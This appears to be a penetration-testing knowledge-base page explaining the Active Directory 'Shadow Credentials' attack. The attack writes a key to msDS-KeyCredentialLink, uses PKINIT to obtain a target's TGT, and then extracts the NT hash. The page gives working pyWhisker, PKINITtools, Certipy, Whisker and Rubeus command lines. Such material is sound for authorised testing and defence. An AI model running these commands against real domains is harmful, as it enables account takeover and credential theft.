---
title: Shadow Credentials
description: Leverage PKINIT for ACL Abuse
categories: [Active Directory, Privilege Escalation]
tags: [Active Directory, Privilege Escalation, Lateral Movement, ACL Abuse, Shadow Credentials, PKINIT]
weight: 2
---

## Theory
If the attacker has the appropriate permission to overwrite the `msDS-KeyCredentialLink` attribute of an account, **Shadow Credentials** may be used to obtain a TGT for the target account by leveraging PKINIT. Furthermore, [UnPAC-the-hash]({{< relref "/docs/active_directory/movement/adcs/unpac_the_hash/">}}) may be used to obtain the account's NT hash.

Requirements for this technique are:
1. The target DC must support Windows Server 2016+ key-trust authentication and the domain schema must include `msDS-KeyCredentialLink`.
2. The DC handling PKINIT must have a suitable certificate and private key. It need not host the CA; a bare key pair is not enough.
3. We control an account that can write the target account's `msDS-KeyCredentialLink` attribute (for example, through effective `GenericAll`, `GenericWrite`, or attribute-specific write access).

The abuse procedure for Shadow Credentials involves:
1. Attacker creates an RSA public-private key pair.
2. Attacker creates an X.509 certificate configured with the public key.
3. Attacker creates a KeyCredential structure featuring the raw public key and adds it to the `msDS-KeyCredentialLink` attribute.
4. Attacker authenticates using PKINIT with the certificate and the private key, and obtains the user's TGT through key-trust mapping.

### Linux Perspective
[pyWhisker](https://github.com/ShutdownRepo/pywhisker) may be used from a Linux attacker machine to create a key pair and add the public key to the `msDS-KeyCredentialLink` attribute of the target user. It then generates a PKCS#12 file containing the certificate and private key in the current working directory.
```bash
pywhisker -d $DOMAIN -u $USER -p $PASS --target $TARGET --action add [--use-ldaps]
```
Next, we authenticate to the domain via PKINIT with the `.pfx` certificate generated in the previous command and obtain a TGT for the target user using `gettgtpkinit.py` from [PKINITtools](https://github.com/dirkjanm/PKINITtools). The TGT will be saved in `$TGT_FILEPATH`.
```bash
gettgtpkinit.py -cert-pfx $CERT_PATH -pfx-pass $CERT_PASS $DOMAIN/$TARGET $TGT_FILEPATH
```

Instructions for extracting the target account's NT hash can be found in this article dedicated to [UnPAC the hash]({{< relref "/docs/active_directory/movement/adcs/unpac_the_hash/" >}})


Certipy's `shadow auto` subcommand adds a Shadow Credential, authenticates via PKINIT, and attempts to retrieve a TGT and NT hash of the target user via UnPAC the hash. It also attempts to restore the previous Key Credentials; verify restoration rather than assuming cleanup succeeded after an error.
```bash
certipy shadow auto -u $USER@$DOMAIN_FQDN -p $PASS -account $TARGET -target $DC_IP -ns $DC_IP
```

### Windows Perspective
From a domain Windows machine, we may use [Whisker](https://github.com/eladshamir/Whisker) to add a Shadow Credential to the target user.
```cmd
Whisker.exe add /target:$TARGET /domain:$DOMAIN_FQDN /dc:$DC_HOST /path:$CERT_PATH /password:$PFX_PASS
```
Then, we may use [Rubeus](https://github.com/GhostPack/Rubeus) to request a TGT for the target object. Rubeus then prints the TGT in base64 on the console. The `/getcredentials` option will conduct UnPAC the hash for us.
```cmd
.\Rubeus.exe asktgt /getcredentials /show /user:$USER /certificate:$B64_CERT /password:$CERT_PASS `
    /domain:$DOMAIN_FQDN /dc:$DC_HOST /nowrap
```
